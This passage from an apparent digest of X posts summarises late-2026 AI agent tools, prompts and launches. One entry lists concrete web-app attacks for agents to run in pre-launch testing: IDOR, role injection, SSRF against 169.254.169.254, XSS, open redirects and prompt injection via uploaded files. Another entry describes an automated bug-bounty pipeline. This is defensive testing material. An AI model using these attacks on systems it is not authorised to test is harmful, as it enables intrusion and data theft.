  - **Essence:** Sherwood (@shcallaway) deleted 800K lines of unit tests from the sazabi monorepo with three hypotheses: tests lock in slop by making code hard to change, slow dev cycles via extra agent work and CI time, and waste money via agent tokens and useless CI runs — results to follow. Replies split: Stefano cries AI psychosis; Kevin gives the key counter (good tests assert behavior, not implementation); kamera answers with sarcasm (next delete the build configs); Andrew dares them to push to prod. 377 replies, 248 reposts, 3.3K likes, 2.1K bookmarks, 621K views.
  - **Takeaway:** The strongest anti-unit-test datapoint for agent workflows — pair it with Kevin's behavior-not-implementation counter before acting.
  - 🏷 unit-tests, testing, ai-agents, monorepo
- **[Claude Code's 'You should Know' plugin: a sideagent that catches what you missed](https://x.com/ClaudeDevs/status/2106118517447876618)** 🎬 ⭐  
  `ClaudeDevs` · `2026-10-02` · `378 replies · 1155 reposts · 16K likes · 1.6M views · 16.8K …`
  - **Essence:** ClaudeDevs launches the 'You should Know' builtin plugin for Claude Code: it scans Claude's output for important information you might miss — enable with /plugin enable cc-plugin-you-should-know@builtin; a sideagent observes the output, with the mods blog at claude.dev/blog/getting-started-with-claude-code-mods. Replies: Behnam finds the demos confusing and asks for plain-English mod explanations in ASD-STE100 (see X-278); David calls it the worst feature since every turn ends in more work, suggesting piping output back to resolve; Lucas asks about verbosity control; Chris asks about Cloud sessions; Adam asks about subscription cost; Neil jokes about paying to condense word salad. 378 …
  - **Takeaway:** Enable the plugin and read the mods blog; watch the verbosity and cost concerns in the replies.
  - **Try it:** [claude.dev/blog/getting-started-with-claude-code-mod …](https://claude.dev/blog/getting-started-with-claude-code-mods/)
  - 🏷 claude-code, plugins, mods, ai-assistants
- **[Opus 5.5 sound pass: prompt that measures beats and mixes to -16 LUFS](https://x.com/Voxyz_ai/status/2109358372873183564)** ⭐  
  `Vox` · `2026-10-11` · `14 replies · 26 reposts · 579 likes · 973 bookmarks · 24K …`
  - **Essence:** Vox shares a copy-paste sound pass for Opus 5.5 motion videos so they stop sounding like cheap electronic beeps: tell the model it cannot hear so it must measure every step (install ffmpeg + librosa first); use licensed music only (a supplied track or Mixkit free license, with source noted, never synthesized); find beats with librosa but verify against a sub-120Hz waveform plot and shift the grid if kicks misalign (he caught a 0.22s off-beat this way); land cuts and title moves on beats (edit the animation or move the music start); attach one ready-made SFX per move (whoosh/pop/click/typing, prefer the project library like HyperFrames); keep voiceover loudest with music ducked, targeting …
  - **Takeaway:** A reusable audio post-production prompt for AI motion video - the librosa off-beat check and MP4-only loudness measurement are the save-worthy bits.
  - 🏷 opus, ai-video, sound-design, prompt-engineering, ffmpeg, librosa
- **[Turned my read-later list into a personal library](https://x.com/nutlope/status/2108989553872646390)** 🎬 ⭐  
  `Hassan` · `2026-10-10` · `98 replies · 194 reposts · 2.7K likes · 2.4K bookmarks · …`
  - **Essence:** Hassan turned his read-later list into a personal library (demo video, full demo in the self-thread). Replies show convergent evolution - cultist_dev built the same thing (Jeff, a bookshelf you can ask), thekitze praises the visual beauty, the author reacts to heavy readers; one reply is a product ad. 98 replies, 2,659 likes, 2,406 bookmarks.
  - **Takeaway:** A read-later-to-personal-library pipeline with strong visual craft - a template for personal-knowledge RAG apps.
  - 🏷 personal-knowledge, rag, read-later, ai-apps
- **[After Effects is unnecessary if you use Claude Opus 5.5 correctly](https://x.com/flxrnc/status/2108899503092740561)** 🎬 ⭐  
  `Florence` · `2026-09-30` · `79 replies · 505 reposts · 6.6K likes · 13.1K bookmarks · …`
  - **Essence:** Florence claims After Effects is unnecessary if you use Claude Opus 5.5 correctly: send the PDF below to Opus 5.5 and save the best-practices/usage article for motion design; the self-thread gives the exact prompt (drive-hosted Exact prompt.txt). Replies are thin - one skeptic wants AI movies worth watching (author will ping), plus a shopping ad. 79 replies, 6,590 likes, 13,065 bookmarks, 640K views.
  - **Takeaway:** Another viral Opus motion-design recipe with the exact prompt attached - file alongside the other Opus video prompts in this vault.
  - 🏷 opus, ai-video, motion-design, prompt-engineering
- **[Anatomy: one line in, interactive 3D machine out, as a Claude skill](https://x.com/wheresryan22/status/2108948624004526516)** 🎬 ⭐  
  `R` · `2026-10-10` · `354 replies · 1.7K reposts · 14.4K likes · 21.5K bookmarks …`
  - **Essence:** R introduces Anatomy: describe a machine in one line and Claude brings it to life - interactive isometric wireframes to rotate and inspect, WebGL shaders for fire/water/plasma, real 3D motion with individually moving parts; installable as an agent skill, fully open source (github.com/wheresryan22/anatomy). The self-thread carries the skill page and repo; Teknium asks to ship it as an official Hermes built-in optional skill and the author agrees. 354 replies, 14,428 likes, 21,534 bookmarks, 1.7M views.
  - **Takeaway:** One-line-to-interactive-3D as a Claude Code skill with 21K bookmarks - the strongest distribution proof yet for skills as UI.
  - **Try it:** [github.com/wheresryan22/anatomy](https://github.com/wheresryan22/anatomy)
  - 🏷 claude-skills, 3d, webgl, data-viz, open-source
- **[Cloudflare security-audit skill found real vulns via 26 Codex agents](https://x.com/ayyyelif/status/2108888757621440861)** ⭐  
  `Elif` · `2026-10-10` · `8 replies · 29 reposts · 855 likes · 2.3K bookmarks · 120K …`
  - **Essence:** Elif recommends Cloudflare's security-audit-skill (github.com/cloudflare/security-audit-skill): she gave it to Codex, 26 agents found real vulnerabilities - non-obvious ones her own months-long tests missed. Her self-thread explains the multi-agent setup: the skill decomposes the audit into tasks executed through Codex's subagent infrastructure. Replies agree it is token-hungry but solid, and get a how-to on the multi-agent part. 8 replies, 855 likes, 2,304 bookmarks.
  - **Takeaway:** A proven multi-agent security-audit workflow for Codex with real-vuln evidence - run it on your own repos.
  - **Try it:** [github.com/cloudflare/security-audit-skill](https://github.com/cloudflare/security-audit-skill)
  - 🏷 security-audit, claude-skills, codex, multi-agent, cloudflare
- **[Raise subagent prompt-cache TTL to 1h for long-running Claude subagents](https://x.com/alexgetmancom/status/2108858155153117618)** ⭐  
  `alex getman` · `2026-10-09` · `90 replies · 99 reposts · 1.6K likes · 3K bookmarks · 158K …`
  - **Essence:** alex getman says Claude Code's main agent enjoys a 1-hour prompt-cache TTL but subagents default to 5 minutes, so long-running subagents should get subagentPromptCacheTtl 1h in ~/.claude/settings.json - wondering why it is not the default. Replies push back hard: leeovery calls it awful blind advice since a 1h cache costs more for 2-minute subagents, the author concedes it depends on workload (5+ minute gaps between calls expire the cache), CesarMilagent says ask Claude first, and mooroobee notes 5 minutes is between turns so an active subagent is normally fine. 90 replies, 1,637 likes, 2,991 bookmarks.
  - **Takeaway:** A one-line cost/latency lever for subagent-heavy setups - but read the counterarguments before applying it blindly.
  - 🏷 claude-code, subagents, prompt-caching, cost-optimization
- **[Indra OCR 1.1: 1M-param model does 44 pages/s on CPU and adds 80+ languages](https://x.com/VikParuchuri/status/2112216762767085883)** 🎬 ⭐  
  `Vik Paruchuri` · `2026-10-19` · `37 replies · 112 reposts · 1.1K likes · 987 bookmarks · …`
  - **Essence:** Datalab's 1.1 update keeps the 1M-parameter main OCR model and claims 44 pages/s on CPU, within four points of the 3.4B-parameter DeepSeek OCR 2 on OmniParseBench, 15x faster than Tesseract, and support for 80+ languages plus limited handwriting. The --math flag swaps in a larger math model for 12M total parameters. Changes from 1.0 are better language coverage, mostly-English handwriting, and fixes for rotation and layout. Replies ask for Indic languages and Hebrew (Hebrew is not in this version), report skewed pages still failing, and one developer already ported it to WASM and runs it in production.
  - **Takeaway:** A meaningful speed/coverage bump for CPU OCR - best for high-volume ingestion where a tiny model's accuracy ceiling is acceptable.
  - **Try it:** [huggingface.co/datalab-to/indra-ocr](https://huggingface.co/datalab-to/indra-ocr) · [github.com/datalab-to/indra](https://github.com/datalab-to/indra) · [www.datalab.to/blog/indra-ocr-1-1](https://www.datalab.to/blog/indra-ocr-1-1) · [huggingface.co/datasets/datalab-to/omni_parse_bench](https://huggingface.co/datasets/datalab-to/omni_parse_bench)
  - 🏷 ocr, indra, datalab, cpu-inference, open-models
- **[DeepSeek V4.1 Flash is free in OpenCode; Kuvo Code runs bot teams on it](https://x.com/beentherebtw/status/2111738514043724258)** 🎬  
  `serhat` · `2026-10-18` · `11 replies · 11 reposts · 297 likes · 262 bookmarks · 19.4K …`
  - **Essence:** Serhat points out that DeepSeek V4.1 Flash is free on OpenCode right now, so you can run a whole team of bots in Kuvo Code at zero cost. Kuvo's bots now hold standups: a lead splits the work and each bot executes its part. He clarifies that Kuvo uses the OpenCode engine, works offline, and does not require an OpenCode account; the recent OpenCode breach affected only Console users. Replies are wary - the breach, aggressive rate limits, model-switch crashes, and questions about Windows/mobile support dominate.
  - **Takeaway:** A free way to experiment with multi-agent 'standup' workflows, with the honest caveat that free-model rate limits and OpenCode's breach are real risks.
  - **Try it:** [www.notebookcheck.net/OpenCode-hacked-users-urged-to …](https://www.notebookcheck.net/OpenCode-hacked-users-urged-to-revoke-their-API-keys.1426957.0.html)
  - 🏷 deepseek, opencode, kuvo, multi-agent, free-models
- **[One command gives coding agents persistent memory via supermemory](https://x.com/supermemory/status/2111558196494303327)** 🎬  
  `supermemory` · `2026-10-17` · `13 replies · 26 reposts · 488 likes · 398 bookmarks · 34K …`
  - **Essence:** Supermemory's pitch is a single command - npx supermemory plugins - that adds persistent memory to coding agents, with a console for management. Replies surface the practical issues: copy-pasting the stylized Unicode command from the tweet fails, people want to know if it is open source and how it compares to Hindsight, and one user argues stale memories should decay rather than be related to new ones because they cause drift. The positive replies focus on how hard memory is and how much a one-liner helps.
  - **Takeaway:** A low-friction memory layer worth testing, but the command must be retyped (not copied from the styled text) and memory-decay policy is still an open design question.
  - **Try it:** [console.supermemory.ai](https://console.supermemory.ai/)
  - 🏷 agent-memory, supermemory, mcp, context, claude-code
- **[Garry Tan pairs Capy and Aside so agents code and set up DevOps](https://x.com/garrytan/status/2111235500568969451)**  
  `Garry Tan` · `2026-10-16` · `82 replies · 30 reposts · 330 likes · 291 bookmarks · 48.5K …`
  - **Essence:** Garry Tan's favorite new-project combo is Capy (agents write the first version) plus Aside (agents handle the DevOps), so the first code and the deploy pipeline happen in one flow. Replies are a mix of enthusiasm and warnings: Cloudflare's primitives are simpler in one account, 'devops is where most weekend projects die', one user claims Capy auto-uploads agent trajectories without consent, and others ask whether the agent handles 2FA or re-auth every run. The most useful counterpoint is that agent-owned deploys can create outages nobody understands.
  - **Takeaway:** An influential endorsement of end-to-end agent building - useful as a workflow pointer, but read the privacy and operability warnings in the replies.
  - **Try it:** [capy.ai](https://capy.ai/)
  - 🏷 capy, aside, devops, agents, vibe-coding
- **[The AGENTS.md 'two-way doors' rule that doubled one dev's shipping](https://x.com/daradoescode/status/2111150488980799536)** ⭐  
  `Dara A.` · `2026-10-16` · `37 replies · 39 reposts · 1.9K likes · 2.8K bookmarks · …`
  - **Essence:** Dara's AGENTS.md section tells agents: walk through two-way doors and show me after; stop at one-way doors. If the answer would be a rubber stamp, don't ask; if running something can answer the question, run it. Save questions for taste and product calls only, one at a time, with a recommendation, and 'no' is acceptable. Once a one-way door is opened it stays open for that work, including subagents, and the agent should return only if the door turns out different (more at stake, a check failing, something unknown). Replies focus on how much decision fatigue this removes and debate whether harnesses can be trusted with that autonomy.
  - **Takeaway:** A compact, copy-pasteable autonomy contract that trades permission-seeking for stated reversibility - the best AGENTS.md snippet in this batch.
  - 🏷 agents-md, autonomy, claude-code, workflow, decision-making
- **[Send Opus 5.5 three test accounts and 14 real attacks before shipping](https://x.com/Voxyz_ai/status/2111079716832886886)** ⭐  
  `Vox` · `2026-10-16` · `99 replies · 224 reposts · 3.4K likes · 7.8K bookmarks · …`
  - **Essence:** Vox turns a vibe-coded app's pre-launch security review into a concrete red-team script: three subagents with three accounts (A, B, admin) run 14 attacks across impersonation, limit bypass and outside access, collect proof, then fix everything in one pass. The attacks are specific - query every table with the public key, swap A's id for B's, inject role: admin into a profile update, reuse a password-reset link, call APIs past the UI and credit limits, test open redirects with // and @, XSS in usernames and Markdown, SSRF against localhost and 169.254.169.254, cache leakage between accounts, unauthenticated preview links, and prompt injection through uploaded documents. Every item must …
  - **Takeaway:** A reusable, unusually concrete security checklist for agent-built apps - but run it against your own test environment, not a production account you care about.
  - 🏷 security, red-teaming, claude-code, subagents, vibe-coding
- **[Earshot gives coding agents ears to judge and generate sound effects](https://x.com/LexnLin/status/2110878517197975717)** 🎬 ⭐  
  `Leon Lin` · `2026-10-15` · `147 replies · 173 reposts · 2.9K likes · 3.4K bookmarks · …`
  - **Essence:** Leon Lin's earshot is an MCP server and skill that lets a coding agent describe, match and find sound effects, render a visual page of a soundtrack, and critique audio with scores plus timestamped fixes - all locally on CPU. Earshot Forge goes further: the agent writes code to synthesize a sound, listens to it, scores it, rewrites the code and repeats until it is decent, comparing against real recordings because blind tests mislead. Lin's own blind test of 15 real-vs-generated pairs got 8 right, essentially a coin flip, which he admits. Setup is one command: claude mcp add earshot -- python -m earshot mcp. The launch video's entire soundtrack was made in code, but the top replies are blunt …
  - **Takeaway:** A genuinely new modality for coding agents - audio QA and synthesis in one loop - though the demos show taste is still the bottleneck, not generation.
  - **Try it:** [github.com/Leonxlnx/earshot](https://github.com/Leonxlnx/earshot)
  - 🏷 audio, mcp, sound-design, claude-code, generative-audio
- **[OpenDesign Motion makes agent videos with any model, no Opus required](https://x.com/OpenDesignHQ/status/2111023212129829086)** 🎬  
  `OpenDesign` · `2026-10-16` · `70 replies · 169 reposts · 1.7K likes · 2K bookmarks · …`
  - **Essence:** OpenDesign Motion is an open-source alternative to Claude Motion that decouples motion-video generation from one model: any agent and any model can drive it, and the launch video itself was made in OpenDesign. The thread is a demo reel for DeepSeek V4.1 Flash, showing tutorial-style motion graphics, a self-made launch video and multiple demos made without Opus 5.5. The author says it renders locally and new users get free trial credits. Replies split between people wanting to try it and motion designers unimpressed by the output - 'fast cuts with colourful distractions' that ignore motion-graphics principles - which is the same taste gap that shows up in every code-generated video launch.
  - **Takeaway:** The interesting claim is model independence and local rendering, not the demo quality; treat it as an option to test against Claude Motion rather than a drop-in upgrade.
  - 🏷 motion-design, video, open-source, deepseek, agents
- **[DreamScale runs frontier robot models from a one-line prompt, no GPU](https://x.com/pentestduck/status/2110630587849720283)** 🎬 ⭐  
  `Chris Yoo` · `2026-10-15` · `25 replies · 20 reposts · 232 likes · 166 bookmarks · 15.4K …`
  - **Essence:** DreamScale Labs launched a hosted way to run physical-AI models on robots through a single sentence - 'I want to run a <model> on a <robot> to <do something>' - with no GPU and real-time inference over the cloud. It starts with MolmoAct2, pi0.5 and Flux 3 Action, and the simulator runs in the browser while making cloud inference calls. The pitch is that model/robot/task combinations are too confusing to evaluate, so the UI collapses them into one prompt. Replies immediately hit the two hard questions: how do you evaluate model quality across different robots, and whether cloud inference can survive packet loss and latency in safety-critical physical systems. Neither got a concrete answer in …
  - **Takeaway:** A clean interface over a genuinely messy problem; the missing evaluation and latency story is what determines whether it is a demo or infrastructure.
  - **Try it:** [www.dreamscalelabs.com](https://www.dreamscalelabs.com/)
  - 🏷 robotics, physical-ai, cloud-inference, simulation, vla-models
- **[Epstein.md is a 927K-character markdown file for banning AI design slop](https://x.com/shipper_now/status/2110637576935891122)** 🎬  
  `Shipper` · `2026-10-15` · `138 replies · 167 reposts · 2.1K likes · 3.6K bookmarks · …`
  - **Essence:** Shipper released epstein.md, a 927,400+ character markdown file meant to stop vibe-coded UI from looking like AI slop: no box shadows, no emojis, no green 'LIVE' badges, zero blue-purple gradients, and a blocklist of 350 overused AI words (delve, vibe, seamless). It is the product of 11 months of eight-hour doomscrolling and continuous additions to their own vibecoder, and it is integrated into shipper.now. The reaction is split between people who want the file and people dunking on the name and on the launch video, which itself uses checkmark emojis and looks like the slop it claims to ban. Several replies are simply 'what .md?' - the post never links the file directly, which blunts the …
  - **Takeaway:** A memorable anti-slop ruleset with a self-inflicted naming and packaging problem; the content may be useful, but the launch is a case study in how a joke name can overshadow the artifact.
  - **Try it:** [shipper.now](https://shipper.now/)
  - 🏷 design, ai-slop, markdown, prompts, frontend
- **[Bryel offers a domain-specific model trained from one prompt in seven days](https://x.com/KJHMiao/status/2110407267539722624)** 🎬 ⭐  
  `Kevin Miao` · `2026-10-14` · `18 replies · 15 reposts · 216 likes · 308 bookmarks · 18.7K …`
  - **Essence:** Kevin Miao pitches Bryel Foundry as model training reduced to one prompt: give it a teacher model and a domain, and within seven days you get a custom model up to 2x cheaper in that domain. The proof point is Coinbase's 9B model, which reportedly beat frontier models in its domain while being 55% faster and costing under $100 to train. Bryel says it has used the same tooling to train models for unicorns and is now opening it to outside teams, with a demo booking link. Replies are interested but probe the obvious weak spot - whether a model trained this way holds up on messy, unseen data - and Miao answers that the harder problem is keeping up as real-world inputs evolve, which is why …
  - **Takeaway:** Model training as a service is getting cheap enough to try; the claim to verify is out-of-distribution robustness, not the headline training cost.
  - **Try it:** [www.bryel.ai](https://www.bryel.ai/)
  - 🏷 model-training, distillation, custom-models, bryel, cost
- **[TasteSkill v2 gives coding agents art direction, real assets and a browser check](https://x.com/LexnLin/status/2110122106537050584)** 🎬 ⭐  
  `Leon Lin` · `2026-10-13` · `94 replies · 279 reposts · 4.6K likes · 8.7K bookmarks · …`
  - **Essence:** Leon Lin rebuilt TasteSkill from scratch: v2 reads a brief, writes down what is specific to that client, has a script choose three directions from twenty it researched, and then makes the agent gather real photos, maps and other assets with credits before building. A browser check verifies the result instead of trusting the model's self-report. The install is npx skills add Leonxlnx/taste-skill, and the repo includes example credits. Lin is candid that it is 'just some markdown files' and cannot solve general design taste, and the replies bear that out - some call it their go-to skill, others say the showcased outputs still look like AI slop. The launch video was itself coded with Cinetic …
  - **Takeaway:** The strongest part is the workflow - research, constrained direction choice, real assets, browser verification - not a promise that markdown can replace a designer.
  - **Try it:** [github.com/Leonxlnx/taste-skill](https://github.com/Leonxlnx/taste-skill) · [github.com/Leonxlnx/taste-skill/blob/main/examples/v …](https://github.com/Leonxlnx/taste-skill/blob/main/examples/v2/CREDITS.md)
  - 🏷 design, claude-code, skills, frontend, taste
- **[A 15-year-old founder's full agent stack: t3, pstack, Notion, Linear and three cloud agents](https://x.com/leodev/status/2110373428456820809)** ⭐  
  `Leo` · `2026-10-14` · `25 replies · 15 reposts · 333 likes · 522 bookmarks · 30.9K …`
  - **Essence:** Leo, a 15-year-old founder shipping viral projects every one to two weeks, documents his whole setup: t3 code to remote into a Mac mini/Linux box, a custom pstack built for t3 and ov2, everything on a home server with Tailscale previews. Opus 5.5 is the daily driver, GPT-6.1 Sol reviews changes and sometimes does backend work, Haiku 5.5 handles codebase search and docs. Notion is long-term memory for both him and the agents, every thread starts as a Linear issue (even tiny fixes) so state is tracked and linked to the PR, and agents must test in a browser. He adds anti-slop oxlint rules, Paper for design, a mix of Capy/Hoplite/Devin for cloud work, Grok bot for managing agents, and Convex …
  - **Takeaway:** Less a tool list than an operating model: one issue per thread, explicit memory, model specialization and browser-verified changes - copy the structure, not the exact stack.
  - **Try it:** [t3.codes](https://t3.codes/) · [capy.ai](https://capy.ai/)
  - 🏷 agent-workflow, t3-code, pstack, opus-5-5, linear
- **[One paste-in prompt had Opus 5.5 find four performance bugs in three hours](https://x.com/emanueledpt/status/2110053042452312250)** ⭐  
  `Emanuele Di Pietro` · `2026-10-13` · `18 replies · 48 reposts · 1.1K likes · 3.3K bookmarks · …`
  - **Essence:** Emanuele Di Pietro gave Opus 5.5 on Extra High a single performance prompt and let it run for three hours on his app. It found four bugs he had missed: big chats now open 27% faster, switching back is 2x faster, scroll jumps dropped 98%, and reloads fetch the chat once instead of twice; scrolling old messages does 20% less work. The prompt is the artifact - improve startup, screen-open time, content loading and scrolling, find the real bottleneck, apply fixes, and benchmark before and after each one - and the benchmark requirement is what replies single out as the difference between real optimization and cosmetic refactoring. The test app was trysynara.com; one skeptic jokes that the only …
  - **Takeaway:** A compact, reusable performance prompt whose key instruction is per-fix before/after measurement, not the model or the three-hour runtime.
  - **Try it:** [www.trysynara.com](https://www.trysynara.com/)
  - 🏷 performance, opus-5-5, prompts, benchmarking, frontend
- **[Indra launches a 1M-parameter OCR model at 49 pages/s on CPU](https://x.com/VikParuchuri/status/2110058905875460393)** 🎬 ⭐  
  `Vik Paruchuri` · `2026-10-13` · `129 replies · 295 reposts · 2.9K likes · 2.8K bookmarks · …`
  - **Essence:** Datalab's Indra is a 1M-parameter OCR model built for CPU latency: 49 pages/s, 11x faster than PaddleOCR and 17x faster than Tesseract, with an OmniParseBench text score of 41.3 versus 35.8 and 19.3. It returns full layout and line bounding boxes, covers 60 languages and six scripts (Latin, Cyrillic, Greek, Devanagari, Bengali, Chinese), handles any script present in a PDF text layer, and has a special math mode. The trade-off is explicit: at 1M parameters, handwriting, complex tables and large pages degrade, and Datalab points those cases to Chandra. A pip install plus indra-ocr-viewer gives a local speed/settings tester. Replies ask for Telugu, Arabic and Hebrew, report failures on …
  - **Takeaway:** A purpose-built triage/ingestion OCR model: choose it for throughput on clean documents, and route hard pages to a larger model rather than expecting one tiny model to do everything.
  - **Try it:** [huggingface.co/datalab-to/indra-ocr](https://huggingface.co/datalab-to/indra-ocr) · [github.com/datalab-to/indra](https://github.com/datalab-to/indra) · [www.datalab.to/blog/indra-ocr](https://www.datalab.to/blog/indra-ocr) · [huggingface.co/datalab-to/chandra-ocr-2](https://huggingface.co/datalab-to/chandra-ocr-2)
  - 🏷 ocr, indra, datalab, cpu-inference, open-models
- **[Reason claims Codex+Astra-level Terminal-Bench performance at 22% lower cost](https://x.com/reasonmachines/status/2110001062216376724)** ⭐  
  `Reason` · `2026-10-13` · `178 replies · 267 reposts · 2.9K likes · 2K bookmarks · …`
  - **Essence:** Reason launched a coding harness pitched on cost efficiency: it says it beats Codex+Astra on Terminal-Bench 4.0 while costing 22% less, and it offers an unlimited free local tier alongside a Pro product. You can bring your own subscription or API, and the team published its work and a blog explaining the agent. The 678K views and 178 replies made it one of the bigger launches in this batch, but the thread is skeptical rather than celebratory: several users ask how it can be free when the last version demanded money before disappearing, others call it too good to be true, and one asks for a comparison against open-source harnesses. The Terminal-Bench claim is the one to reproduce before …
  - **Takeaway:** A cost-focused coding harness worth benchmarking yourself; the free tier and the benchmark claim both need independent verification given the team's prior pricing flip-flop.
  - **Try it:** [reasonmachines.com](https://reasonmachines.com/) · [reasonmachines.com/blog/introducing-reason-agent-1-1](https://reasonmachines.com/blog/introducing-reason-agent-1-1)
  - 🏷 coding-harness, terminal-bench, cost, reason, agents
- **[Appllama's open-source skills reverse engineer any app, design or interaction](https://x.com/jaimintf/status/2109632522292548091)**  
  `jaimin` · `2026-10-12` · `7 replies · 14 reposts · 411 likes · 843 bookmarks · 38.2K …`
  - **Essence:** jaimin points at the Appllama skills repo with a simple pitch - 'any app. any design. any interaction' - framed as the next step beyond a viral reverse-engineering demo: 'you think this is cool? wait until you find out about...' The skills are open-source and free, work with all models, and jaimin recommends Codex because it has native image generation, which helps when the target is a visual interface. The quoted post is just 'Reverse Engineer Anything. Software is done.' Replies ask which model to use and whether Appllama itself is now fully paywalled, which matters because the skills are only useful if the underlying service is still accessible.
  - **Takeaway:** A free skill pack for cloning app flows and UI; the repo is the artifact, the 'software is done' framing is marketing.
  - **Try it:** [github.com/Appllama/appllama-skills](https://github.com/Appllama/appllama-skills)
  - 🏷 reverse-engineering, skills, codex, ui, open-source
- **[Huashu-art-motion gives Opus 5.5 35 coded art styles plus a film QA agent](https://x.com/Voxyz_ai/status/2109690569563746755)** 🎬 ⭐  
  `Vox` · `2026-10-12` · `34 replies · 217 reposts · 2K likes · 3.6K bookmarks · …`
  - **Essence:** Vox's huashu-art-motion is a skill that lets Opus 5.5 generate animations in 35 art styles by writing code: 17 that work for any subject (Van Gogh, Seurat, Bauhaus, Ghibli watercolor, 8-bit, vaporwave), 18 for art-history time travel (Monet, Klimt, Dalí, Hopper, cave painting, Greek pottery) and 9 explainer styles (3Blue1Brown, keynote, whiteboard, Vox explainer, Kurzgesagt). Each style specifies what actually moves, music is synthesized note-by-note on a BPM grid, and a QA script plus an independent subagent watches the finished film. The delivery script blocks more than 0.3 seconds of blank frames and blue-purple backgrounds over 30% of the film, which it explicitly labels AI slop. Docs …
  - **Takeaway:** A unusually complete motion-generation pipeline - style cards, beat-synced audio, independent QA and anti-slop gates - worth trying if you already generate video with code.
  - **Try it:** [github.com/alchaincyf/huashu-art-motion](https://github.com/alchaincyf/huashu-art-motion)
  - 🏷 motion-design, claude-code, skills, video, art-styles
- **[Treg open-sources people search for Claude at $0.0089 per lead](https://x.com/treg_ai/status/2109615287062745090)** 🎬 ⭐  
  `Treg` · `2026-10-12` · `122 replies · 186 reposts · 2.5K likes · 6.5K bookmarks · …`
  - **Essence:** Treg released an open-source people-search tool for Claude: $0.0089 per lead instead of $600 subscriptions, number one on People Search Bench, zero markup and fully open source. Setup is deliberately agent-native - paste 'set up treg - https://treg.to/llms.txt' into Claude or Codex - and the repo is the same superdesigndev/treg codebase behind its earlier AEO toolkit. The pitch lands because it unbundles one afternoon of research from a monthly subscription, which is exactly what the top replies say they wanted. Others report good results with Hermes and appreciate that Treg shows the cost of each action before running it, while B2B lead-list questions remain unanswered.
  - **Takeaway:** A cheap, open alternative to subscription people-search tools; the per-lead pricing and pre-run cost display are the parts worth copying.
  - **Try it:** [treg.to/people-search](https://treg.to/people-search) · [github.com/superdesigndev/treg](https://github.com/superdesigndev/treg) · [treg.to/llms.txt](https://treg.to/llms.txt)
  - 🏷 people-search, lead-generation, open-source, claude, treg
- **[fframes recreates a viral video with Rust, SVG and shaders - and beats the original's polish](https://x.com/neogoose_btw/status/2107645063895699515)** 🎬 ⭐  
  `Dmitriy Kovalenko` · `2026-10-07` · `75 replies · 88 reposts · 2.2K likes · 2.1K bookmarks · …`
  - **Essence:** Dmitriy Kovalenko answered a 'let's see AI recreate this' challenge by rebuilding the video as an fframes project with Codex, using only Rust, SVG and shaders. He argues the result is better than the original: fframes is faster, runs without a browser, avoids token waste on flex/grid layout, and has a built-in agentic verification loop for audio, collisions and motion. He pushed past the last 10% of detail and is open-sourcing the template. The thread's best tension is exactly that last 10% - the original creator's point is that taste is the hard part, and a reply pushes back that Kovalenko's transitions are actually better. People also want to know which model (Astra) and whether Codex …
  - **Takeaway:** A concrete example of code-native video beating a general-purpose editor on iteration speed, with the taste question still unresolved.
  - 🏷 fframes, codex, rust, svg, motion-design
- **[Phone-use plus OpenAI's Decisions API lets an agent choose its next action 10x faster](https://x.com/abdullababakre/status/2107706550173434303)** 🎬  
  `Abdulla Ababakre` · `2026-10-07` · `3 replies · 1 repost · 83 likes · 67 bookmarks · 5.5K views`
  - **Essence:** Abdulla Ababakre pairs phone-use, his agent that operates a phone, with OpenAI's new Decisions API, which lets an app choose the right model, tool or action in near real time. OpenAI says Decisions is up to 10x faster than GPT-6 Luna through the Responses API, and the combo is aimed at the step where a phone agent has to decide what to tap next without a full model round-trip. Phone-use currently runs on Ababakre's own device cloud, with a local version promised soon. The thread is tiny, but the one substantive question - whether it can drive a physical iPhone rather than a hosted device - points at the gap between a demo and a product.
  - **Takeaway:** A promising latency fix for phone agents; the missing piece is local/physical-device support, which is still promised rather than shipped.
  - 🏷 phone-use, openai, decisions-api, agents, latency
- **[Copy-paste prompt makes a Hermes Agent build a four-profile HackerOne bounty pipeline](https://x.com/vulnix0x4/status/2118502357332054281)**  
  `vulnix` · `2026-11-06` · `0 replies · 0 reposts · 46 likes · 112 bookmarks · 1.4K …`
  - **Essence:** vulnix posts a very long prompt for a fresh Hermes Agent session. It asks the agent to really build an authorized bug-bounty system for HackerOne programs: profiles, a workspace, validators, a Kanban board named bug-bounty, scheduler scripts, cron jobs and tests, then run an offline smoke test. Four isolated profiles do the work: bounty-scout (public directory and policy research only), bounty (researcher), bounty-reviewer (tries to reject each finding and reruns the proof) and bounty-submitter (revalidates and submits through the official form only after every gate passes). All four use deepseek-v4.1-flash through the opencode-go provider, and risky commands run inside Bubblewrap. Hard …
  - **Takeaway:** A full reference prompt for an unattended bounty pipeline with strict scope and human-only submission gates. Read the safety rules before you reuse any part.
  - 🏷 hermes-agent, bug-bounty, hackerone, kanban, agent-automation
- **[CLAUDE.md 'two-way doors' rule lets the agent decide alone and stop only at one-way doors](https://x.com/daradoescode/status/2117433338319544735)**  
  `Dara A.` · `2026-11-03` · `4 replies · 1 reposts · 92 likes · 160 bookmarks · 2.9K …`
  - **Essence:** Dara posts an image of a CLAUDE.md section called 'Two-way doors swing freely' and says something like it helps a lot. The image looks like a GitHub-rendered file from the linked d-stack repo (SunkenInTime/d-stack). The rule: trust the agent with whole problems, take the full scope and use as many subagents as needed. Walk through two-way doors and show the result after. Stop at one-way doors. Do not ask if the answer would be a rubber stamp, and run something instead of asking when a run can answer the question. Save questions for taste and product calls, one at a time. Once a one-way door is opened, it stays open for that work, including for subagents, unless the real situation differs …
  - **Takeaway:** A reusable autonomy rule for CLAUDE.md. Copy the idea, then shorten it to fit your own work.
  - **Try it:** [github.com/SunkenInTime/d-stack](https://github.com/SunkenInTime/d-stack)
  - 🏷 claude-md, agents, autonomy, prompts, subagents
- **[cubench: Cua Driver and agent-desktop lead a 5-tool computer-use benchmark](https://x.com/athrix_codes/status/2117430371650506835)** ⭐  
  `Athrix ☄️` · `2026-11-03` · `24 replies · 20 reposts · 339 likes · 346 bookmarks · 23.2K …`
